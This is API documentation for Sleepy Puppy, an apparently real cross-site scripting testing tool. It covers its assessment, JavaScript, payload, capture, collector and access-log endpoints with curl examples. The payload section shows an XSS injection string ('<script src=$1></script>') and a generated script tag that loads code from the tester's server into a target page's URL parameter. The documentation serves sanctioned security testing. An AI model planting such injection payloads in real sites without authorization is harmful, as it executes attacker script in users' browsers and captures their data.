#API#
The API can be used for tool development and automation.  

##API Authentication##
After creating an admin account, navigate to the Admin model in the Sleepy Puppy UI and copy the token.  You will need the token to perform any API requests.

![Token](http://i.snag.gy/vpLj9.jpg "Token")

You *MUST* send the token as a header in each request (except the `javascript_loader` endpoint).  Every API call must have the following header in the request:

Token: \<your token here\>

Here is an example for creating a new Assessment:

    POST /api/assessments HTTP/1.1
    Token: 7bf26bd2a9782a3a3422b6abb5c2d0ebe58999a984bf0bcf8197f56f84f0c878cfd37c76c0339b12
    Content-Type: application/json
    Content-Length: 29
    

    {"name": "My eComm Assessment"}
    

##Assessment API##

**API Calls**

| HTTP Method | URI | ACTION | 
| ----------- | --- | ------ |
| GET | http://[hostname]/api/assessments | Retrieve a list of assessments |
| GET | http://[hostname]/api/assessments/[id] | Retrieve a specific assessment | 
| POST | http://[hostname]/api/assessments | Create a new assessment |
| PUT | http://[hostname]/api/assessments/[id] | Update a specific assessment |
| DELETE | http://[hostname]/api/assessments/[id]  | Delete an assessment|

**JSON parameters**

| Parameter | Type | Required | Description | 
| --------- | ---- | -------- | ----------- |
| id | integer | True (For PUT/GET/DELETE| id field for PUT/GET/DELETE requests|
| name | string | True | The application or assessment identifier | 

Here is an example to create a new Assessment using curl:

```bash
curl -v -H "Content-Type: application/json" -H "Token: 7bf26bd2a9782a3a3422b6abb5c2d0ebe58999a984bf0bcf8197f56f84f0c878cfd37c76c0339b12" -X POST -d '{"name": "eCommerce API Review"}' https://127.0.0.1:443/api/assessments
```

##Javascript API##

**API Calls**

| HTTP Method | URI | ACTION | 
| ----------- | --- | ------ |
| GET | http://[hostname]/api/javascript | Retrieve a list of JavaScripts |
| GET | http://[hostname]/api/javascript/[id] | Retrieve a specific JavaScript | 
| POST | http://[hostname]/api/javascript | Create a new JavaScript |
| PUT | http://[hostname]/api/javascript/[id] | Update a specific JavaScript |
| DELETE | http://[hostname]/api/payloads/[id]  | Delete a JavaScript|

**JSON parameters**

| Parameter | Type | Required | Description | 
| --------- | ---- | -------- | ----------- |
| id | integer | True (For PUT/GET/DELETE| id field for PUT/GET/DELETE requests|
| name | string | True | The name of the JavaScript| 
| code | string | False | The JavaScript code | 
| notes | string | False | Notes on the JavaScript | 

Here is an example to retrieve a specific JavaScript using curl:

```bash
curl -v -H "Content-Type: application/json" -H "Token: 7bf26bd2a9782a3a3422b6abb5c2d0ebe58999a984bf0bcf8197f56f84f0c878cfd37c76c0339b12" -X GET https://127.0.0.1:443/api/javascript/1
```

##Javascript Loader##

**API Calls**

| HTTP Method | URI | ACTION | 
| ----------- | --- | ------ |
| GET | http://[hostname]/api/javascript_loader/<id> | Retrieve an ordered list of JavaScripts associated with a Payload |

Here is an example to retrieve a list of JavaScripts for a Payload using curl:

```bash
curl -v -H "Content-Type: application/json" -H "Token: 7bf26bd2a9782a3a3422b6abb5c2d0ebe58999a984bf0bcf8197f56f84f0c878cfd37c76c0339b12" -X GET https://127.0.0.1:443/api/javascript_loader/1
```

##Payload API##

**API Calls**

| HTTP Method | URI | ACTION | 
| ----------- | --- | ------ |
| GET | http://[hostname]/api/payloads | Retrieve a list of payloads |
| GET | http://[hostname]/api/payloads/[id] | Retrieve a specific payload | 
| POST | http://[hostname]/api/payloads | Create a new payload |
| PUT | http://[hostname]/api/payloads/[id] | Update a specific payload |
| DELETE | http://[hostname]/api/payloads/[id]  | Delete a payload|

**JSON parameters**

| Parameter | Type | Required | Description | 
| --------- | ---- | -------- | ----------- |
| id | integer | True (For PUT/GET/DELETE| id field for PUT/GET/DELETE requests|
| assessment | string | True | The application or assessment identifier | 
| payload | string | True | The injection string.  Can also use $1 as plaeholder for payload | 
| method | string | False | The request method (GET/POST/PUT/DELETE) | 
| url | string | False | The URL you are testing | 
| parameter | string | False | The parameter you are testing |
| notes | string | False | Notes on the payload | 
| snooze | boolean | False | If snooze is enabled, no JavaScripts will be expected for this Payload | 
| run_once | boolean | False | If run_once is enabled, the Payload will only execute JavaScripts one time | 

Here is an example to retrieve a specific payload using curl:

```bash
curl -v -H "Content-Type: application/json" -H "Token: 7bf26bd2a9782a3a3422b6abb5c2d0ebe58999a984bf0bcf8197f56f84f0c878cfd37c76c0339b12" -X GET  https://127.0.0.1:443/api/payloads/1
```

Here is an example JSON body you can send to generate a new payload:

**POST Request**

    {
        "assessment": "Example",
        "payload": "<script src=$1></script>",
        "method": "GET",
        "parameter": "UID",
        "notes": "",
        "url": "http://www.foo.com/what.php?UID=2343"
    }
    
**POST Response**

    HTTP/1.0 201 CREATED
    Content-Type: application/json
    Content-Length: 200
    Date: Tue, 04 Feb 2014 00:30:14 GMT
    
    {
        "assessment": "Example", 
        "id": 2, 
        "method": "GET", 
        "notes": "", 
        "parameter": "UID", 
        "payload": "<script src=\"//127.0.0.1:443/x?u=None\"></script>",
        "url": "http://www.foo.com/what.php?UID=2343"
    }

       
##Capture API##

**API Calls**

| HTTP Method | URI | ACTION | 
| ----------- | --- | ------ |
| GET | http://[hostname]/api/captures | Retrieve a list of Captures |
| GET | http://[hostname]/api/captures/[id] | Retrieve a specific Capture | 
| DELETE | http://[hostname]/api/captures/[id]  | Delete a Capture|

Here is a curl example to get a specific Capture based on id:

```
curl -v -H "Content-Type: application/json" -H "Token: 7bf26bd2a9782a3a3422b6abb5c2d0ebe58999a984bf0bcf8197f56f84f0c878cfd37c76c0339b12" -X GET  https://127.0.0.1:443/api/captures/1
```

##Generic Collector API##

**API Calls**

| HTTP Method | URI | ACTION | 
| ----------- | --- | ------ |
| GET | http://[hostname]/api/generic_collector | Retrieve a list of Generic Collections |
| GET | http://[hostname]/api/generic_collector/[id] | Retrieve a Generic Collection | 
| DELETE | http://[hostname]/api/generic_collector/[id]  | Delete a Generic Collection|

Here is a curl example to get a specific Generic Collection based on id:

```
curl -v -H "Content-Type: application/json" -H "Token: 7bf26bd2a9782a3a3422b6abb5c2d0ebe58999a984bf0bcf8197f56f84f0c878cfd37c76c0339b12" -X GET  https://127.0.0.1:443/api/generic_collection/1
```

##Access Log API##

**API Calls**

| HTTP Method | URI | ACTION | 
| ----------- | --- | ------ |
| GET | http://[hostname]/api/access_log | Retrieve a list of the Access Log |
| GET | http://[hostname]/api/access_log/[id] | Retrieve a specific Access Log | 
| DELETE | http://[hostname]/api/access_log/[id]  | Delete an Access Log|

Here is a curl example to get a specific Access Log based on id:

```
curl -v -H "Content-Type: application/json" -H "Token: 7bf26bd2a9782a3a3422b6abb5c2d0ebe58999a984bf0bcf8197f56f84f0c878cfd37c76c0339b12" -X GET  https://127.0.0.1:443/api/access_log/1
```